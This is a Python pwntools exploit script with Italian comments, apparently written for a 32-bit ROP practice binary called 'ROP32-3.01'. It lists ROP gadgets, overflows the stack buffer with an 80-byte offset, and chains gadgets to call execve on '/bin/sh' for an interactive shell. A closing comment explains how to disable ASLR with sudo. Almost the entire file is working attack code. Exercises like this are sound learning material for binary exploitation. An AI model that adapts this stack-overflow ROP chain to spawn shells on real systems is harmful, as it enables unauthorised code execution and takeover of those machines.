#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template ROP32-3.01
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'ROP32-3.01')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak *0x{exe.entry:x}
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x8048000)

io = start()
'''
0x08048606 : pop eax ; int 0x80
0x08048873 : pop ebp ; cld ; leave ; ret
0x08048603 : pop ebp ; jmp 0x8048590
0x080488f7 : pop ebp ; lea esp, [ecx - 4] ; ret
0x0804872b : pop ebp ; ret
0x080488f6 : pop ebx ; pop ebp ; lea esp, [ecx - 4] ; ret
0x08048609 : pop ebx ; pop ecx ; ret
0x08048958 : pop ebx ; pop esi ; pop edi ; pop ebp ; ret
0x08048435 : pop ebx ; ret
'''

popeax = 0x08048606
popebx = 0x08048435
offset = 80 # Lo trovo facenco cyclic -l indirizzo di ritorno dopo un crush da bufferoverflow

kernel = popeax + 1

binsh = 0xf7f30140

payload = flat(
    offset*b'A',
    popebx, binsh,
    popeax, 0x0b,
)

io.sendlineafter(b'Enter a number: ', payload)

io.interactive()

# Per farlo funzionare bisogna disattivare l'ASLR (Address Space Layout Randomization), in modo che linux stesso non cambi il punto di esecuzione ogni volta.
# echo 0 | sudo tee /proc/sys/kernel/randomize_va_space 